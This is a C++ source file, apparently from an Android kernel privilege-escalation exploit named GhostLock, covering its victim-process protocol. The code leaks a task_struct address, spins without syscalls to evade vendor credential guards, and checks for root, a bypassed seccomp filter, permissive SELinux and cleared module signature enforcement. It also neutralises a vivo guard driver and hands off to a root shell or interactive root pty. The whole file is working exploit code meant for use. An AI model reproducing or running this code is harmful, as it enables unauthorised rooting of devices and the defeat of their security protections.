/*
 * GhostLock — victim process protocol: spawn, command pipe loop, root handoff.
 *
 * Split out of main.cpp; the statement order and log text are unchanged.
 */

#include "session/victim_process.hpp"

#include "attack/ops.hpp"
#include "guard/guard_driver.h"
#include "kernel/constants.hpp"
#include "vrko/vrko_tag.h"
#include "support/native_resource.hpp"

#include <array>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/syscall.h>
#include <termios.h>
#include <cstring>

namespace ghostlock::session::victim {
    /* Root-shell debug arm: a CLI run may ask for an interactive root shell
     * with no manager handoff (execute.sh --shell). The pty pair is created
     * per victim spawn; the worker gets the slave as its controlling terminal
     * and the parent relays the master to its own terminal. */
    static bool root_shell_requested() {
        const char *value = getenv("GHOSTLOCK_ROOT_SHELL");
        return value != nullptr && value[0] == '1' && value[1] == '\0';
    }

    static bool create_root_shell_pty(VictimContext &p) {
        p.pty_master.reset();
        p.pty_slave.reset();
        support::UniqueFd master(open("/dev/ptmx", O_RDWR | O_NOCTTY | O_CLOEXEC));
        if (!master.valid()) {
            pr_warning("root shell: /dev/ptmx failed errno=%d\n", errno);
            return false;
        }
        int32_t unlock = 0;
        if (ioctl(master.get(), TIOCSPTLCK, &unlock) != 0) {
            pr_warning("root shell: TIOCSPTLCK failed errno=%d\n", errno);
            return false;
        }
        int32_t ptn = 0;
        if (ioctl(master.get(), TIOCGPTN, &ptn) != 0) {
            pr_warning("root shell: TIOCGPTN failed errno=%d\n", errno);
            return false;
        }
        char pts[32] = {};
        snprintf(pts, sizeof(pts), "/dev/pts/%d", ptn);
        support::UniqueFd slave(open(pts, O_RDWR | O_NOCTTY | O_CLOEXEC));
        if (!slave.valid()) {
            pr_warning("root shell: open %s failed errno=%d\n", pts, errno);
            return false;
        }
        /* Both endpoints must survive the select route's low-fd clobber. */
        const int32_t high_base =
                static_cast<int32_t>(kernel::PSELECT_ROUTE_NFDS) + 64;
        const int32_t high_master = fcntl(master.get(), F_DUPFD_CLOEXEC, high_base);
        const int32_t high_slave = fcntl(slave.get(), F_DUPFD_CLOEXEC, high_base);
        if (high_master < 0 || high_slave < 0) {
            pr_warning("root shell: F_DUPFD failed errno=%d\n", errno);
            if (high_master >= 0) close(high_master);
            if (high_slave >= 0) close(high_slave);
            return false;
        }
        p.pty_master.reset(high_master);
        p.pty_slave.reset(high_slave);
        pr_info("root shell: pty %s ready master=%d slave=%d\n", pts, high_master,
                high_slave);
        return true;
    }
    /* rooted exits kfree the static init_cred (w2 stores it with no
 * get_cred). park forever, oom_score_adj -1000 so lmkd skips us. */
    static void park_child_process_forever(void) {
        {
            support::UniqueFd adj(open("/proc/self/oom_score_adj", O_WRONLY | O_CLOEXEC));
            if (adj.valid()) {
                const char value[] = "-1000";
                (void) write(adj.get(), value, sizeof(value) - 1);
            }
        }
        /* A parked victim must outlive the run without holding caller sockets
         * or route fd-backup descriptors open: otherwise the caller's adb
         * session never sees EOF on its socket after the native parent exits. */
        if (syscall(SYS_close_range, 0U, ~0U, 0U) != 0) {
            for (int32_t fd = 0; fd < 4096; fd++) (void) close(fd);
        }
        for (;;) pause();
    }

    /* Allocate the page the W2 spin protocol shares with the child. Failure is
     * not fatal: the stage falls back to the old blocked-read protocol. */
    static void alloc_spin_page(VictimContext &p) {
        p.release_spin_page();
        void *page = mmap(nullptr, sizeof(SpinPage), PROT_READ | PROT_WRITE,
                          MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (page == MAP_FAILED) {
            pr_warning("victim spin: mmap failed errno=%d; using the blocked-read protocol\n",
                       errno);
            return;
        }
        auto *spin = static_cast<SpinPage *>(page);
        memset(spin, 0, sizeof(*spin));
        spin->cpu = kSpinCpuNone;
        p.spin = spin;
    }

    /* Child side: after the arm command, leave the kernel for the whole window.
     * Pinning and signal blocking happen first, while the task is unrooted; from
     * `spin_child_ready` until the release the loop makes no syscall, so a vendor
     * guard that compares credentials at syscall entry/exit sees nothing. */
    static void spin_for_release(VictimContext &p) {
        SpinPage *page = p.spin;
        if (page == nullptr) return;
        const uint32_t seq = spin_child_begin(page);

        /* The child inherited the forking thread's mask -- the native main
         * thread is pinned to the driver CPU -- so the inherited mask is not
         * the allowed set. Widen it by trying each CPU outside the pair and the
         * driver: the cgroup cpuset is the real bound, and the first success is
         * the pin. */
        uint32_t chosen = kSpinCpuNone;
        const uint32_t main_cpu = page->main_cpu;
        const uint32_t consumer_cpu = page->consumer_cpu;
        const uint32_t driver_cpu = page->driver_cpu;
        /* 64 covers every Android SoC; the rest of CPU_SETSIZE never exists. */
        constexpr uint32_t kSpinMaxCpu = 64;
        for (uint32_t cpu = 0; cpu < kSpinMaxCpu; cpu++) {
            if (cpu == main_cpu || cpu == consumer_cpu || cpu == driver_cpu) continue;
            cpu_set_t set;
            CPU_ZERO(&set);
            CPU_SET(static_cast<int32_t>(cpu), &set);
            if (sched_setaffinity(0, sizeof(set), &set) == 0) {
                chosen = cpu;
                break;
            }
        }
        if (chosen != kSpinCpuNone) {
            struct sched_param param{};
            param.sched_priority = 0;
            (void) sched_setscheduler(0, SCHED_IDLE, &param);
            (void) setpriority(PRIO_PROCESS, 0, 19);
        }

        /* A delivered signal would enter rt_sigreturn -- a syscall whose entry
         * and exit could straddle the credential write. */
        sigset_t all{};
        sigset_t old{};
        sigfillset(&all);
        const int32_t blocked = (sigprocmask(SIG_BLOCK, &all, &old) == 0);

        page->cpu = chosen;
        page->flags = (chosen != kSpinCpuNone) ? kSpinFlagPinned : kSpinFlagNoOffPairCpu;
        spin_child_ready(page, seq);
        while (spin_child_released(page, seq) == 0) {
            __asm__ volatile("" ::: "memory");
        }
        if (blocked) (void) sigprocmask(SIG_SETMASK, &old, nullptr);
    }

    static void close_shell_io_fds_for_victim(void);

    static void child_main(VictimContext &p) {
        /* W2b (vr.ko clear) and W3 (seccomp clear) each zero this task's
         * thread_info.flags word, which on arm64 also clears TIF_TAGGED_ADDR
         * (bit 26).  With Scudo-tagged heap pointers every later syscall
         * carrying a heap pointer fails access_ok() with EFAULT; save the
         * tagged-address ABI before those writes and re-apply it on every
         * command (idempotent; bit 26 only). */
        const long tagged_addr = vrko_tagged_addr_save();
        p.task_read.reset();
        p.cmd_write.reset();
        p.uid_read.reset();
        p.pty_master.reset();
        close_shell_io_fds_for_victim();
        setpgid(0, 0); /* own group; the parent kills the whole tree on timeout */
        fcntl(p.uid_write.get(), F_SETFD, FD_CLOEXEC); /* keep the probe pipe out of the
                                          * root shell / ksud chain */
        prctl(PR_SET_NAME, "ghostleaf_0123456789");
        /* a real leak reproduces, a fluke vote winner does not. w2 writes to
     * this address, so two runs must agree or the leak is discarded. */
        uintptr_t my_task = attack::perf_find_task();
        int32_t leak_agreed = 0;
        for (int32_t i = 0; i < 2 && my_task; i++) {
            uintptr_t again = attack::perf_find_task();
            if (again == my_task) {
                leak_agreed = 1;
                break;
            }
            my_task = again;
        }
        if (!leak_agreed) my_task = 0;
        write(p.task_write.get(), &my_task, sizeof(my_task));
        p.task_write.reset();
        if (!my_task) _exit(1);
        char cmd;
        while (read(p.cmd_read.get(), &cmd, 1) == 1) {
            vrko_tagged_addr_restore(tagged_addr);
            if (cmd == 'C') {
                uint32_t uid = getuid();
                write(p.uid_write.get(), &uid, sizeof(uid));
            } else if (cmd == 'F') {
                /* Forked finit_module probe after W3 cleared TIF_SECCOMP and
             * seccomp.mode: mode==2 re-arms TIF_SECCOMP on fork (probe hits the
             * filter); mode==0 lets it run filter-free to a normal errno. Forked
             * so SIGSYS costs only this. */
                uint32_t code = 0xffffffff;
                int32_t probe_pipe[2];
                if (pipe(probe_pipe) == 0) {
                    pid_t probe = fork();
                    if (probe == 0) {
                        close(probe_pipe[0]);
                        /* Forked probe: keep default SIGSYS so the filter kills it. */
                        signal(SIGSYS, SIG_DFL);
                        errno = 0;
                        long r = syscall(__NR_finit_module, 0, 0, 0);
                        uint32_t out = (r == 0) ? 0 : static_cast<uint32_t>errno;
                        ssize_t nw = write(probe_pipe[1], &out, sizeof(out));
                        (void) nw;
                        _exit(0);
                    }
                    close(probe_pipe[1]);
                    int32_t st = 0;
                    if (waitpid(probe, &st, 0) == probe && WIFEXITED(st)) {
                        ssize_t nr = read(probe_pipe[0], &code, sizeof(code));
                        if (nr != static_cast<ssize_t>(sizeof(code))) code = 0xfffffffe;
                    } else {
                        code = 0xfffffffd; /* probe killed by a signal (SIGSYS) */
                    }
                    close(probe_pipe[0]);
                }
                write(p.uid_write.get(), &code, sizeof(code));
            } else if (cmd == 'M') {
                /* Report comm length + first byte to tell which side a leaf=1 write
             * landed: comm "ghostleaf_012345" zeroed at [target] reads len 0, at
             * [target+8] len 8, untouched len 15. */
                std::array < char, 24 > comm{};
                support::UniqueFd cf(open("/proc/self/comm", O_RDONLY | O_CLOEXEC));
                if (cf.valid()) {
                    const ssize_t n = read(cf.get(), comm.data(), comm.size() - 1);
                    (void) n;
                }
                size_t len = strlen(comm.data());
                while (len > 0 && comm[len - 1] == '\n') {
                    comm[len - 1] = 0;
                    len--;
                }
                uint32_t report =
                        (static_cast<uint32_t>(len) << 8) | static_cast<uint32_t>(static_cast<unsigned char>(comm[0]));
                write(p.uid_write.get(), &report, sizeof(report));
            } else if (cmd == 'N' || cmd == 'A') {
                /* Shared vivo guard driver: N = neutralise on, A = auto
                 * recheck. The existing cmd/uid pipes carry the driver protocol
                 * for the duration of the handshake. */
                struct guard_driver_child_config gc;
                memset(&gc, 0, sizeof gc);
                gc.module_name = "hooks_defend";
                gc.options = HD_OPT_NONE;
                gc.auto_mode = (cmd == 'A') ? 1 : 0;
                {
                    const std::string &helper_dir =
                            config::runtime_config_snapshot().guard_helper_dir;
                    gc.helper_dir = helper_dir.empty() ? nullptr
                                                       : helper_dir.c_str();
                }
                gc.log = [](void *opaque, const char *line) {
                    (void) opaque;
                    pr_info("[guard-child] %s\n", line);
                };
                pr_info("[guard-child] run mode=%s\n",
                        gc.auto_mode ? "auto" : "on");
                const int grc = guard_driver_child_run(p.uid_write.get(),
                                                       p.cmd_read.get(), &gc);
                pr_info("[guard-child] rc=%d\n", grc);
                if (grc != 0) {
                    p.cmd_read.reset();
                    p.uid_write.reset();
                    _exit(5);
                }
            } else if (cmd == 'S') {
                spin_for_release(p);
            } else if (cmd == 'P') {
                /* w2 rooted this task; park */
                p.cmd_read.reset();
                p.uid_write.reset();
                p.pty_slave.reset(); /* the parked child never runs the root shell */
                park_child_process_forever();
            } else if (cmd == 'G' || cmd == 'X') {
                pr_info("handoff: root script path=%s\n", (config::runtime_config_snapshot().root_script_path.c_str()));
                break;
            }
        }
        p.cmd_read.reset();
        if (getuid() != 0) {
            p.uid_write.reset();
            _exit(1);
        }
        /* Don't leak app-side fds into the root shell chain: ksud/zygisk
     * daemons must not keep their write ends open. */
        /* Every live descriptor above stdio must not leak into the exec chain,
         * however high the soft limit goes; the old 1024 cutoff missed the
         * descriptors the spray opens past it. */
        int32_t fd_limit = 1024;
        struct rlimit nofile_limit{};
        if (getrlimit(RLIMIT_NOFILE, &nofile_limit) == 0 &&
            nofile_limit.rlim_cur != RLIM_INFINITY &&
            nofile_limit.rlim_cur <= static_cast<rlim_t>(1048576)) {
            fd_limit = static_cast<int32_t>(nofile_limit.rlim_cur);
        }
        for (int32_t fd = 3; fd < fd_limit; fd++) {
            int32_t fl = fcntl(fd, F_GETFD);
            if (fl >= 0) fcntl(fd, F_SETFD, fl | FD_CLOEXEC);
        }
        /* Pin the path in a stack buffer before fork/exec. The RuntimeConfig path
     * is now std::string-owned; passing its heap pointer straight into execl()
     * failed with EFAULT at the kernel boundary even though userspace could
     * print it, so the exec path must travel in process-stable stack storage. */
        std::array < char, 320 > script_path{};
        snprintf(script_path.data(), script_path.size(), "%s",
                 config::runtime_config_snapshot().root_script_path.c_str());
        pid_t worker = fork();
        if (worker == 0) {
            /* Detach into a brand-new session: the independent root shell owns the
         * whole chain (ksud late-load + module watch) and must survive the
         * exploit parent killing this group on timeout. */
            if (setsid() < 0) _exit(1);
            if (p.pty_slave.valid()) {
                /* Root-shell debug arm: make the pty slave the controlling
                 * terminal so the root script's interactive shell has job
                 * control and receives terminal signals. */
                if (ioctl(p.pty_slave.get(), TIOCSCTTY, 0) != 0)
                    pr_warning("root shell: TIOCSCTTY failed errno=%d\n", errno);
                (void) dup2(p.pty_slave.get(), STDIN_FILENO);
                (void) dup2(p.pty_slave.get(), STDOUT_FILENO);
                (void) dup2(p.pty_slave.get(), STDERR_FILENO);
                p.pty_slave.reset();
            }
            errno = 0;
            support::UniqueFd probe(open(script_path.data(), O_RDONLY | O_CLOEXEC));
            pr_info("handoff: script open fd=%d errno=%d path=%s\n", probe.get(), errno,
                    script_path.data());
            execl("/system/bin/sh", "sh", script_path.data(),
                  static_cast<char *>(nullptr));
            pr_warning("execl root script failed path=%s errno=%d\n",
                       script_path.data(), errno);
            _exit(1);
        }
        pr_info("handoff: root shell worker pid=%d\n", worker);
        if (worker < 0) {
            pr_warning("fork() for root shell failed errno=%d; parking rooted child\n", errno);
            p.uid_write.reset();
            p.pty_slave.reset();
            park_child_process_forever();
        }
        /* the worker holds a fresh cred copy; this task holds the raw init_cred */
        p.pty_slave.reset(); /* only the worker keeps the slave open */
        p.uid_write.reset();
        park_child_process_forever();
    }

    /* The select route rebinds every fd < PSELECT_ROUTE_NFDS whose bit is set:
     * move the parent-held ends above that range. A failure fails the spawn --
     * fork() needs no descriptor, so the child would otherwise run unprotected. */
    static bool move_fd_above_route_range(support::UniqueFd &fd) {
        if (!fd.valid()) return true;
        const int32_t high = fcntl(fd.get(), F_DUPFD_CLOEXEC,
                                   static_cast<int32_t>(kernel::PSELECT_ROUTE_NFDS) + 64);
        if (high < 0) {
            pr_warning("protocol fd %d F_DUPFD failed errno=%d; not forking a "
                       "victim whose endpoint the route can clobber\n",
                       fd.get(), errno);
            return false;
        }
        fd.reset(high);
        return true;
    }

    static pid_t spawn_child(VictimContext &p) {
        std::array<int32_t, 2> p1{}, p2{}, p3{};
        alloc_spin_page(p);
        if (pipe(p1.data()) < 0 || pipe(p2.data()) < 0 || pipe(p3.data()) < 0) return -1;
        p.task_read.reset(p1[0]);
        p.task_write.reset(p1[1]);
        p.cmd_read.reset(p2[0]);
        p.cmd_write.reset(p2[1]);
        p.uid_read.reset(p3[0]);
        p.uid_write.reset(p3[1]);
        /* Parent-held ends must survive the route's fd clobber; the child-side
         * ends live in the child's own table and are unaffected. */
        if (!move_fd_above_route_range(p.task_read) ||
            !move_fd_above_route_range(p.cmd_write) ||
            !move_fd_above_route_range(p.uid_read)) {
            /* The descriptors stay with the context: a retry resets them. */
            return -1;
        }
        /* Root-shell debug arm: create a fresh pty pair per spawn. The child
         * inherits the slave; the parent keeps the master and closes its slave
         * copy below so the master sees EOF when the interactive shell exits. */
        if (root_shell_requested() && !create_root_shell_pty(p)) return -1;
        pid_t child = fork();
        if (child < 0) return -1;
        if (child == 0) {
            child_main(p);
            _exit(1);
        }
        p.task_write.reset();
        p.cmd_read.reset();
        p.uid_write.reset();
        p.pty_slave.reset();
        p.set_child(child);
        return child;
    }

    /* Fork the victim and read back the task pointer perf leaked. */
    std::optional<VictimSpawn> spawn_victim(VictimContext &p) {
        pid_t child = spawn_child(p);
        if (child < 0) return std::nullopt;
        uintptr_t task = 0;
        ssize_t nr = read(p.task_read.get(), &task, sizeof(task));
        p.task_read.reset();
        const uintptr_t leaked = (nr == static_cast<ssize_t>(sizeof(task)))
                                     ? task
                                     : 0;
        return VictimSpawn{child, leaked};
    }

    /* Parent side of the spin. The child inherits the forking thread's mask --
     * the native main thread is pinned to the route's main CPU -- so the parent
     * only publishes the pair to avoid; the child widens its own affinity. */
    static int32_t spin_wait_for_arm(const SpinPage *page, uint32_t seq) {
        /* The child publishes armed before it starts spinning, so a healthy arm
         * is sub-millisecond; the bound covers a heavily preempted child. */
        constexpr int32_t kArmTimeoutMs = 2000;
        for (int32_t waited = 0; waited < kArmTimeoutMs; waited++) {
            if (spin_parent_armed(page, seq)) return 1;
            usleep(1000);
        }
        return 0;
    }

    int32_t arm_w2_spin(void *context) {
        auto *stage = static_cast<w2_stage_context *>(context);
        SpinPage *page = stage->pipes.spin;
        if (page == nullptr || stage->victim_dead) return 0;
        if (stage->spin_armed) return 1;
        const auto &cfg = config::runtime_config_snapshot();
        page->main_cpu = static_cast<uint32_t>(cfg.main_cpu);
        page->consumer_cpu = static_cast<uint32_t>(cfg.consumer_cpu);
        page->driver_cpu = cfg.driver_cpu >= 0 ? static_cast<uint32_t>(cfg.driver_cpu)
                                               : kSpinCpuNone;
        page->cpu = kSpinCpuNone;
        const uint32_t seq = spin_parent_arm(page);
        errno = 0;
        if (write(stage->pipes.cmd_write.get(), "S", 1) != 1) {
            const int32_t sent_errno = errno;
            if (sent_errno == EPIPE) {
                pr_warning("victim spin: arm command failed (errno=%d); the victim is gone\n",
                           sent_errno);
                stage->victim_dead = 1;
            } else {
                pr_warning("victim spin: arm command failed (errno=%d)\n", sent_errno);
            }
            return 0;
        }
        if (!spin_wait_for_arm(page, seq)) {
            pr_warning("victim spin: arm timeout\n");
            spin_parent_release(page, seq); /* never strand a late spin */
            return 0;
        }
        stage->spin_seq = seq;
        stage->spin_armed = 1;
        const uint32_t cpu = __atomic_load_n(&page->cpu, __ATOMIC_ACQUIRE);
        const uint32_t flags = __atomic_load_n(&page->flags, __ATOMIC_ACQUIRE);
        pr_info("victim spin: armed seq=%u cpu=%u flags=%u\n", seq, cpu, flags);
        return 1;
    }

    void release_victim_spin(w2_stage_context &stage) {
        SpinPage *page = stage.pipes.spin;
        if (page == nullptr || !stage.spin_armed) return;
        spin_parent_release(page, stage.spin_seq);
        stage.spin_armed = 0;
    }

    int32_t read_sig_enforce_state(void) {
        static constexpr const char *kPath =
                "/sys/module/module/parameters/sig_enforce";
        const int fd = open(kPath, O_RDONLY | O_CLOEXEC);
        if (fd < 0) {
            /* CONFIG_MODULE_SIG=n compiles the parameter out: not enforced. */
            if (errno == ENOENT) return 0;
            pr_warning("sig_enforce: open %s failed errno=%d\n", kPath, errno);
            return -1;
        }
        char buf[8] = {};
        errno = 0;
        const ssize_t got = read(fd, buf, sizeof(buf) - 1);
        const int32_t read_errno = errno;
        close(fd);
        if (got <= 0) {
            pr_warning("sig_enforce: read %s got=%lld errno=%d\n", kPath,
                       static_cast<long long>(got), read_errno);
            return -1;
        }
        const char first = buf[0];
        if (first == 'Y' || first == 'y' || first == '1') return 1;
        if (first == 'N' || first == 'n' || first == '0') return 0;
        pr_warning("sig_enforce: unexpected value byte=0x%02x\n",
                   static_cast<unsigned>(static_cast<unsigned char>(first)));
        return -1;
    }

    int32_t verify_selinux_stage(void *context) {
        (void) context;
        if (!attack::check_selinux_off()) return 0;
        pr_success("SELinux permissive\n");
        return 1;
    }

    int32_t verify_sig_enforce_stage(void *context) {
        (void) context;
        const int32_t state = read_sig_enforce_state();
        if (state < 0) return -1;
        if (state == 0) {
            pr_success("sig_enforce cleared\n");
            return 1;
        }
        return 0;
    }

    int32_t verify_w2_stage(void *context) {
        auto *stage = static_cast<struct w2_stage_context *>(context);
        /* Both early returns here used to be silent, which made two different
         * failures indistinguishable in the log: a child that is dead (EPIPE on
         * the command, or a 0-byte reply) and a child that is alive but never
         * answers (a command written into a full pipe, or EAGAIN on a
         * non-blocking read). Every W2 failure in the rate-fix4 series read as
         * "no output between the round headers" -- two runs of the series were
         * spent on that ambiguity. errno is what tells them apart.
         *
         * A dead child is terminal for the stage: no later attempt can succeed,
         * and each one writes init_cred into a freed task_struct (the
         * 2026-11-22 Realme report). EOF and EPIPE both mean dead; anything
         * else is a live miss and re-arms the spin for the next attempt. */
        if (stage->victim_dead) return -1;

        /* Release first: the child's next syscall is the command read, whose
         * entry snapshot is taken after the credential write. */
        release_victim_spin(*stage);

        errno = 0;
        if (write(stage->pipes.cmd_write.get(), "C", 1) != 1) {
            const int32_t sent_errno = errno;
            if (sent_errno == EPIPE) {
                pr_warning("W2 verify: no command sent (errno=%d); the victim is gone\n",
                           sent_errno);
                stage->victim_dead = 1;
                return -1;
            }
            pr_warning("W2 verify: no command sent (errno=%d); the child is not consuming\n",
                       sent_errno);
            (void) arm_w2_spin(context);
            return 0;
        }

        uint32_t child_uid = 9999;
        errno = 0;
        const ssize_t got = read(stage->pipes.uid_read.get(), &child_uid, sizeof(child_uid));
        if (got == 0) {
            pr_warning("W2 verify: reply read 0 of %llu bytes; the victim is gone\n",
                       static_cast<unsigned long long>(sizeof(child_uid)));
            stage->victim_dead = 1;
            return -1;
        }
        if (got != static_cast<ssize_t>(sizeof(child_uid))) {
            pr_warning("W2 verify: reply read %lld of %llu bytes (errno=%d)\n",
                       static_cast<long long>(got),
                       static_cast<unsigned long long>(sizeof(child_uid)), errno);
            (void) arm_w2_spin(context);
            return 0;
        }
        pr_info("child uid = %u\n", child_uid);
        if (child_uid != 0) {
            (void) arm_w2_spin(context);
            return 0;
        }
        pr_success("child is root!\n");
        return 1;
    }

    int32_t verify_seccomp_probe_stage(void *context) {
        auto *stage = static_cast<struct w2_stage_context *>(context);
        if (write(stage->pipes.cmd_write.get(), "F", 1) != 1) return 0;

        uint32_t code = 0;
        if (read(stage->pipes.uid_read.get(), &code, sizeof(code)) !=
            static_cast<ssize_t>(sizeof(code))) {
            return 0;
        }
        pr_info("seccomp finit_module probe = 0x%x\n", code);
        /* SIGSYS (0xfffffffd) = filter kills; EPERM/ENOSYS = its RET_ERRNO actions.
     * With init_cred + permissive SELinux a real probe fails with a normal
     * errno instead. */
        if (code == 0xfffffffd || code == 0xfffffffe || code == 0xffffffff ||
            code == 1 || code == 38) {
            return 0;
        }
        pr_success("child seccomp filter bypassed (finit_module errno=%u)\n", code);
        return 1;
    }

    int32_t verify_leaf_dir_stage(void *context) {
        auto *stage = static_cast<struct w3_stage_context *>(context);
        if (write(stage->pipes.cmd_write.get(), "M", 1) != 1) return 0;

        uint32_t report = 0;
        if (read(stage->pipes.uid_read.get(), &report, sizeof(report)) !=
            static_cast<ssize_t>(sizeof(report))) {
            return 0;
        }
        size_t len = (report >> 8) & 0xff;
        unsigned char c0 = static_cast<unsigned char>(report & 0xff);
        pr_info("leaf dir probe comm_len=%u comm[0]=%02x\n", (unsigned) len, c0);
        if (len == 8) {
            stage->leaf_to_target8 = 1;
            pr_info("leaf=1 write lands on [target+8]\n");
            return 1;
        }
        if (len == 0) {
            stage->leaf_to_target8 = 0;
            pr_info("leaf=1 write lands on [target]\n");
            return 1;
        }
        if (len == 15) {
            pr_warning("leaf dir probe: comm untouched (write missed the comm field)\n");
            return 0;
        }
        pr_warning("leaf dir probe ambiguous (len=%u c0=%02x)\n", (unsigned) len, c0);
        return 0;
    }

    static bool relay_write_all(int32_t fd, const char *data, size_t len) {
        size_t off = 0;
        while (off < len) {
            const ssize_t n = write(fd, data + off, len - off);
            if (n > 0) {
                off += static_cast<size_t>(n);
                continue;
            }
            if (n < 0 && errno == EINTR) continue;
            return false;
        }
        return true;
    }

    /* Root-shell debug arm: relay the pty master to the caller's terminal
     * (a controlling tty when there is one, else the CLI's saved terminal fd)
     * until the interactive shell closes the slave. The outer terminal goes
     * raw so the inner pty owns echo, line editing and signal keys; the
     * session is also transcribed to <home>/root-shell.log. */
    void pin_root_shell_io_fds(void) {
        if (getenv("GHOSTLOCK_SHELL_IN_FD") == nullptr &&
            getenv("GHOSTLOCK_SHELL_OUT_FD") == nullptr) return;
        if (getenv("GHOSTLOCK_SHELL_PIN_DONE") != nullptr) return;
        setenv("GHOSTLOCK_SHELL_PIN_DONE", "1", 1);
        for (const char *name : {"GHOSTLOCK_SHELL_IN_FD", "GHOSTLOCK_SHELL_OUT_FD"}) {
            const char *raw = getenv(name);
            if (raw == nullptr || raw[0] == '\0') continue;
            const int32_t src = atoi(raw);
            if (src < 3) continue;
            const int32_t hi = fcntl(src, F_DUPFD_CLOEXEC, 2048);
            if (hi >= 0) {
                char num[16] = {};
                snprintf(num, sizeof(num), "%d", hi);
                setenv(name, num, 1);
                /* Drop the low copy so a later fork does not hold it open. */
                close(src);
            }
        }
    }

    /* Forked victims must not keep the relay's socket/tty copies: a parked
     * victim outlives the run and holding them keeps host adb from seeing EOF. */
    static void close_shell_io_fds_for_victim(void) {
        if (getenv("GHOSTLOCK_SHELL_PIN_DONE") == nullptr) return;
        for (const char *name : {"GHOSTLOCK_SHELL_IN_FD", "GHOSTLOCK_SHELL_OUT_FD"}) {
            const char *raw = getenv(name);
            if (raw == nullptr || raw[0] == '\0') continue;
            const int32_t fd = atoi(raw);
            if (fd >= 3) close(fd);
        }
    }

    static int32_t resolve_shell_io_fd(const char *env_name, int32_t fallback, bool for_input) {
        const char *raw = getenv(env_name);
        int32_t fd = fallback;
        if (raw != nullptr && raw[0] != '\0') {
            const int32_t candidate = atoi(raw);
            if (candidate >= 3 && fcntl(candidate, F_GETFD) >= 0) fd = candidate;
        }
        if (for_input) {
            char link[64] = {};
            snprintf(link, sizeof(link), "/proc/self/fd/%d", fd);
            char target[128] = {};
            const ssize_t n = readlink(link, target, sizeof(target) - 1);
            if (n > 0) {
                target[n] = '\0';
                if (strcmp(target, "/dev/null") == 0) return -1;
            }
        }
        return fd;
    }

    int32_t run_root_shell_relay(VictimContext &p) {
        if (!p.pty_master.valid()) return 1;
        int32_t in_fd = resolve_shell_io_fd("GHOSTLOCK_SHELL_IN_FD", STDIN_FILENO, true);
        int32_t out_fd = resolve_shell_io_fd("GHOSTLOCK_SHELL_OUT_FD", STDOUT_FILENO, false);
        if (out_fd < 0) out_fd = STDOUT_FILENO;
        int32_t tty = -1;
        if (in_fd < 0 || !isatty(out_fd)) {
            const int32_t opened = open("/dev/tty", O_RDWR | O_NOCTTY | O_CLOEXEC);
            if (opened >= 0) {
                tty = opened;
                if (in_fd < 0) in_fd = tty;
                if (!isatty(out_fd)) out_fd = tty;
            }
        }
        const bool own_tty = tty >= 0;
        /* A null/closed input must never stop the master->output pump: watch it
         * only while open, and drop it from poll on EOF. */
        int32_t in_poll_fd = in_fd;
        struct termios saved{};
        bool raw_set = false;
        if (in_poll_fd >= 0 && isatty(in_poll_fd) && tcgetattr(in_poll_fd, &saved) == 0) {
            struct termios raw = saved;
            cfmakeraw(&raw);
            if (tcsetattr(in_poll_fd, TCSANOW, &raw) == 0) raw_set = true;
        }
        struct winsize ws{};
        if (ioctl(out_fd, TIOCGWINSZ, &ws) != 0 || ws.ws_row == 0) {
            ws.ws_row = 24;
            ws.ws_col = 80;
            ws.ws_xpixel = 0;
            ws.ws_ypixel = 0;
        }
        (void) ioctl(p.pty_master.get(), TIOCSWINSZ, &ws);
        const std::string log_path =
                config::runtime_config_snapshot().home_dir + "/root-shell.log";
        support::UniqueFd logf(open(log_path.c_str(),
                                    O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644));
        pr_info("root shell: relay started log=%s in_fd=%d out_fd=%d\n",
                log_path.c_str(), in_poll_fd, out_fd);
        struct pollfd fds[2] = {
            {.fd = p.pty_master.get(), .events = POLLIN, .revents = 0},
            {.fd = in_poll_fd, .events = POLLIN, .revents = 0},
        };
        char buf[4096];
        int32_t rc = 0;
        for (;;) {
            fds[1].fd = in_poll_fd;
            const int32_t ready = poll(fds, 2, 200);
            if (ready < 0) {
                if (errno == EINTR) continue;
                rc = 1;
                break;
            }
            if (ready == 0) {
                struct winsize now{};
                if (ioctl(out_fd, TIOCGWINSZ, &now) == 0 && now.ws_row > 0 &&
                    (now.ws_row != ws.ws_row || now.ws_col != ws.ws_col)) {
                    ws = now;
                    (void) ioctl(p.pty_master.get(), TIOCSWINSZ, &ws);
                }
                continue;
            }
            if ((fds[0].revents & (POLLIN | POLLHUP | POLLERR)) != 0) {
                const ssize_t n = read(p.pty_master.get(), buf, sizeof(buf));
                if (n <= 0) break; /* EIO once every slave copy is closed */
                if (!relay_write_all(out_fd, buf, static_cast<size_t>(n))) {
                    rc = 1;
                    break;
                }
                if (logf.valid())
                    relay_write_all(logf.get(), buf, static_cast<size_t>(n));
            }
            if (in_poll_fd >= 0 &&
                (fds[1].revents & (POLLIN | POLLHUP | POLLERR)) != 0) {
                const ssize_t n = read(in_poll_fd, buf, sizeof(buf));
                if (n == 0) {
                    in_poll_fd = -1; /* stdin EOF: keep draining the pty */
                    continue;
                }
                if (n < 0) {
                    if (errno == EINTR) continue;
                    in_poll_fd = -1;
                    continue;
                }
                if (!relay_write_all(p.pty_master.get(), buf, static_cast<size_t>(n))) {
                    rc = 1;
                    break;
                }
                if (logf.valid())
                    relay_write_all(logf.get(), buf, static_cast<size_t>(n));
            }
        }
        if (raw_set) (void) tcsetattr(in_fd, TCSANOW, &saved);
        if (own_tty) close(tty);
        pr_info("root shell: relay ended rc=%d\n", rc);
        return rc;
    }
} // namespace ghostlock::session::victim
